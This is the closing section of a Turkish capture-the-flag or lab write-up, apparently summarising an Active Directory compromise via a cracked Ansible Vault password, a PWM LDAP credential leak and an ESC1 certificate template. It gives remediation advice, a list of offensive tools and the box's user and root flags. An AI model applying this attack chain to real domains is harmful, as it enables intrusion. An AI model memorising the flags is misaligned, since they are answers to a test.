**Genel Sonuç:** Zincirin başlangıcı (okunabilir bir geliştirme paylaşımı) tek başına düşük/orta risk taşısa da, zayıf vault parolası, tehlikeli bir web özelliği ve AD CS yanlış yapılandırması birleşince **tam Domain Compromise**'a kadar ilerledi.

---

## 6. Remediation / Mitigation Önerileri

1. **Paylaşım İzinleri:** `Development` gibi paylaşımlar guest/Everyone için kapatılmalı; otomasyon dosyaları yalnızca CI/CD servis hesaplarına açık olmalı.
2. **Ansible Vault Parola Politikası:** Vault parolaları güçlü, rastgele üretilmeli ve asla kod deposunda/paylaşımda saklanmamalı; mümkünse harici bir KMS/Vault entegrasyonu (HashiCorp Vault, AWS KMS) kullanılmalı.
3. **PWM LDAP Test Özelliğinin Kısıtlanması:** Bu tür "bağlantı testi" özellikleri yalnızca önceden tanımlı, değiştirilemez sunucu adreslerine izin vermeli; keyfi IP/port girişine izin veren yapılandırma test araçları üretim ortamında devre dışı bırakılmalı veya en azından LDAPS (TLS) zorunlu kılınmalı ki düz metin kimlik bilgisi ağda açık dolaşmasın.
4. **MachineAccountQuota Sıfırlanmalı:** `ms-DS-MachineAccountQuota` değeri, gerçekten ihtiyaç olmadıkça **0** yapılmalı; bu, sıradan kullanıcıların keyfi bilgisayar hesabı oluşturmasını (ve bu hesapları Domain Computers'a özel ayrıcalıklardan faydalanmak için kullanmasını) engeller.
5. **ESC1 Şablon Düzeltmesi:** `CorpVPN` şablonunda `ENROLLEE_SUPPLIES_SUBJECT` kaldırılmalı; `Domain Computers` gibi geniş bir grubun bu denli güçlü bir EKU setine (`Client Authentication`, `KDC Authentication` dahil) enroll edebilmesi yeniden değerlendirilmeli.
6. **PKINIT Yapılandırması Gözden Geçirilmeli:** `KDC_ERR_PADATA_TYPE_NOSUPP` hatası, PKINIT'in bu ortamda doğru yapılandırılmadığını gösteriyor; bu durum çözüm değil ama saldırganın başka bir yola (LDAP relay) yönelmesine neden oldu — PKINIT doğru yapılandırılıp **Strong Certificate Mapping** zorunlu kılınmalı.
7. **Grup Üyeliği İzleme:** Event ID 4728 (Domain Admins'e ekleme) her zaman gerçek zamanlı alarm üretmeli.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `ansible2john`, `hashcat`, `ansible-vault`, `responder`, `evil-winrm`, `certipy-ad`, `impacket-addcomputer`, `openssl`, `PassTheCert (passthecert.py)`

### B. Flags

**User Flag:** `8c55996999bfcb4ada2018b95500d702`
**Root Flag:** `a686e090c2a01013ac9c979d4241dcea`
